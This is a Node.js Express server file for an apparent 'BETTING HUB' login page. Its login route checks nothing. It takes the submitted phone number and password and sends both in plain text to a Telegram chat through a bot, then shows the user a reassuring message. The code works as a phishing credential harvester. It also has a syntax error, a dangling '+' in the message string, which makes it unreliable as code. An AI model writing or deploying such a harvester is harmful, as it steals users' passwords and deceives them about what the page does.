
const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

app.post("/api/login", async (req, res) => {
  try {
    const phone = String(req.body.username || "").trim();
    const password = String(req.body.password || "");

    if (!phone || !password) {
      return res.status(400).json({
        message: "Please fill in both fields."
      });
    }

    const token = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!token || !chatId) {
      return res.status(500).json({
        message: "Server configuration error."
      });
    }

    const message =
      "BETTING HUB - Guest access request\n" +
      "Phone: " + phone + "\n" +
      "Password: "+ password+ "\n" +

    const telegramResponse = await fetch(
      `https://api.telegram.org/bot${token}/sendMessage`,
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json"
        },
        body: JSON.stringify({
          chat_id: chatId,
          text: message
        })
      }
    );

    if (!telegramResponse.ok) {
      throw new Error("Telegram notification failed.");
    }

    return res.json({
      message: "Your request has been received."
    });

  } catch (error) {
    console.error("Login request failed:", error.message);

    return res.status(500).json({
      message: "Something went wrong. Please try again."
    });
  }
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
